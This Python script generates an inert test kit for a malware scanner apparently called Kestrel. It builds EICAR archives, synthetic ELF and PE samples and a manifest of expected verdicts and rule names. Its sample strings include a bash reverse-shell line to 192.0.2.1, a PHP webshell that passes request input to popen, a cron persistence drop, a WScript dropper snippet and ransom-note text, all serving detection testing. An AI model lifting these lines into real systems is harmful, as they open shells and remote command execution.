#!/usr/bin/env python3
import gzip
import io
import json
import os
import struct
import sys
import tarfile
import tempfile
import zipfile

EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


def _ensure_safe_dir(out_dir: str) -> str:
    ap = os.path.abspath(out_dir)
    tmp_root = os.path.abspath(tempfile.gettempdir())
    if not (ap == tmp_root or ap.startswith(tmp_root + os.sep) or ap.startswith("/tmp/")):
        raise ValueError(f"Refusing to write testkit outside temp directory: {ap}")
    os.makedirs(ap, exist_ok=True)
    return ap


def _write_inert(out_dir: str, rel: str, data: bytes) -> str:
    p = os.path.join(out_dir, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "wb") as f:
        f.write(data)
    os.chmod(p, 0o644)
    return rel


def _make_elf64(e_type: int = 2, rwx_stack: bool = False, sectionless: bool = False, extra_payload: bytes = b"") -> bytes:
    ehdr = bytearray(64)
    ehdr[0:4] = b"\x7fELF"
    ehdr[4] = 2
    ehdr[5] = 1
    ehdr[6] = 1
    phoff = 64
    phnum = 2 if rwx_stack else 1
    shoff = 0 if sectionless else (phoff + phnum * 56)
    shnum = 0 if sectionless else 3
    shstrndx = 0 if sectionless else 2
    struct.pack_into("<HHIQQQIHHHHHH", ehdr, 16, e_type, 62, 1, 0x400000, phoff, shoff, 0, 64, 56, phnum, 64, shnum, shstrndx)

    phdrs = bytearray(phnum * 56)
    data_off = phoff + phnum * 56 + (0 if sectionless else 3 * 64 + 32)
    payload = b"\xc3" + extra_payload
    if sectionless and len(payload) < 1024:
        # deterministic pseudo-random non-executable padding for high entropy
        payload += bytes((i * 73 + 41) & 0xFF for i in range(1024))
    struct.pack_into("<IIQQQQQQ", phdrs, 0, 1, 5, data_off, 0x400000, 0x400000, len(payload), len(payload), 0x1000)
    if rwx_stack:
        struct.pack_into("<IIQQQQQQ", phdrs, 56, 0x6474E551, 7, 0, 0, 0, 0, 0, 16)

    if sectionless:
        return bytes(ehdr) + bytes(phdrs) + payload

    shdrs = bytearray(3 * 64)
    strtab = b"\x00.text\x00.shstrtab\x00" + b"\x00" * (32 - 17)
    struct.pack_into("<IIQQQQIIQQ", shdrs, 64, 1, 1, 6, 0x400000, data_off, len(payload), 0, 0, 1, 0)
    struct.pack_into("<IIQQQQIIQQ", shdrs, 128, 7, 3, 0, 0, phoff + phnum * 56 + 3 * 64, len(strtab), 0, 0, 1, 0)
    return bytes(ehdr) + bytes(phdrs) + bytes(shdrs) + strtab + payload


def _make_pe(strings_list: list[str], export_name: str | None = None) -> bytes:
    buf = bytearray(4096)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, 0x80)
    pe = 0x80
    buf[pe:pe + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, pe + 4, 0x8664, 1, 0, 0, 0, 0xF0, 0x2022 if export_name else 0x22)
    opt = pe + 24
    struct.pack_into("<H", buf, opt, 0x20B)
    struct.pack_into("<I", buf, opt + 108, 16)
    sh = opt + 0xF0
    buf[sh:sh + 8] = b".text\x00\x00\x00"
    struct.pack_into("<IIIIII", buf, sh + 8, 0x400, 0x200, 0x400, 0x200, 0, 0)
    struct.pack_into("<I", buf, sh + 36, 0x60000020)
    if export_name:
        struct.pack_into("<II", buf, opt + 112, 0x200, 0x100)
        struct.pack_into("<IIIIIII", buf, 0x200 + 12, 0x250, 1, 1, 1, 0x240, 0x244, 0x248)
        struct.pack_into("<I", buf, 0x240, 0x270)
        struct.pack_into("<I", buf, 0x244, 0x250)
        struct.pack_into("<H", buf, 0x248, 0)
        en = export_name.encode("ascii") + b"\x00"
        buf[0x250:0x250 + len(en)] = en
        buf[0x270] = 0xC3
    payload = b"\x00".join(s.encode("ascii") for s in strings_list) + b"\x00"
    return bytes(buf) + payload


def generate_testkit(out_dir: str) -> dict:
    out_dir = _ensure_safe_dir(out_dir)
    samples = []

    def add(rel: str, data: bytes, expected_verdict: str, expected_rule: str = ""):
        _write_inert(out_dir, rel, data)
        samples.append({"file": rel, "expected_verdict": expected_verdict, "expected_rule": expected_rule})

    add("eicar.com", EICAR, "MALICIOUS", "Kestrel_EICAR_Standard_Test")

    zb = io.BytesIO()
    with zipfile.ZipFile(zb, "w") as zf:
        zf.writestr("eicar.com", EICAR)
    add("eicar.zip", zb.getvalue(), "MALICIOUS", "Kestrel_EICAR_Standard_Test")

    tb = io.BytesIO()
    with tarfile.open(fileobj=tb, mode="w:gz") as tf:
        ti = tarfile.TarInfo("eicar.com")
        ti.size = len(EICAR)
        tf.addfile(ti, io.BytesIO(EICAR))
    add("eicar.tar.gz", tb.getvalue(), "MALICIOUS", "Kestrel_EICAR_Standard_Test")

    add("elf_exec_rwx", _make_elf64(e_type=2, rwx_stack=True), "LOW_RISK (findings)")
    add("elf_shared.so", _make_elf64(e_type=3, rwx_stack=True), "LOW_RISK (findings)")
    add("elf_reloc.o", _make_elf64(e_type=1, rwx_stack=True), "LOW_RISK (findings)")
    add("elf_sectionless", _make_elf64(e_type=2, sectionless=True), "MALICIOUS")
    add("elf_disguised.txt", _make_elf64(e_type=2), "SUSPICIOUS", "EXEC_DISGUISED_AS_DOC")

    add("pe_injection.exe", _make_pe(["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"]), "SUSPICIOUS", "KSTL_PE_Remote_Injection_Imports")
    add("pe_hollowing.exe", _make_pe(["CreateProcess", "NtUnmapViewOfSection", "WriteProcessMemory", "SetThreadContext", "ResumeThread"]), "SUSPICIOUS", "KSTL_PE_Process_Hollowing_Imports")
    add("pe_reflective.dll", _make_pe([], export_name="ReflectiveLoader"), "SUSPICIOUS", "KSTL_PE_Reflective_Loader_Export")
    add("readme.pdf", _make_pe(["WriteProcessMemory"]), "SUSPICIOUS", "EXEC_DISGUISED_AS_DOC")

    add("sh_revshell_noext", b"#!/bin/sh\n# inert\necho 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'\n", "MALICIOUS", "Kestrel_Bash_Reverse_Shell")
    add("py_persist_noext", b"#!/usr/bin/env python3\n# inert\nopen('/etc/cron.d/kestrel_test', 'w')\n", "SUSPICIOUS", "SCRIPT_PERSISTENCE_DROP")
    add("php_webshell_noext", b"<?= popen($_REQUEST['c'], 'r'); ?>", "MALICIOUS", "KSTL_PHP_Webshell_Input_To_Exec")
    add("js_dropper_noext", b'// inert\nvar s = "WScript.Shell"; var x = "MSXML2.XMLHTTP"; s.Run("cmd");\n', "SUSPICIOUS", "KSTL_Script_WScript_Run_With_Download")
    add("ps_encoded_noext", b"#!/usr/bin/env pwsh\n# inert\npowershell -EncodedCommand SQBuAGUAcgB0AA==\n", "SUSPICIOUS", "SCRIPT_OBFUSCATED_EXEC")

    add("ransom_note.txt", b"Your important files are encrypted with strong AES. Send bitcoin to wallet 1abc. Contact xxxxxxxxxxxxxxxx.onion within 48 hours.", "SUSPICIOUS", "KSTL_Ransom_Note_Text")
    add("ransom_traits.exe", _make_pe([".docx", ".xlsx", ".pptx", ".sql", ".sqlite", ".vmdk", ".kdbx", "chacha", "files are encrypted"]), "MALICIOUS", "KSTL_Ransomware_Binary_Traits")
    add("ole_macro.doc", b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1" + "VBA".encode("utf-16le") + b"AutoOpen WScript.Shell", "SUSPICIOUS", "KSTL_OLE_Macro_AutoExec_Shell")

    manifest = {"version": 1, "samples": samples}
    _write_inert(out_dir, "manifest.json", json.dumps(manifest, indent=2).encode("utf-8"))
    return manifest


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "/tmp/kestrel_gen_testkit"
    m = generate_testkit(target)
    print(f"Generated {len(m['samples'])} inert samples in {target}")
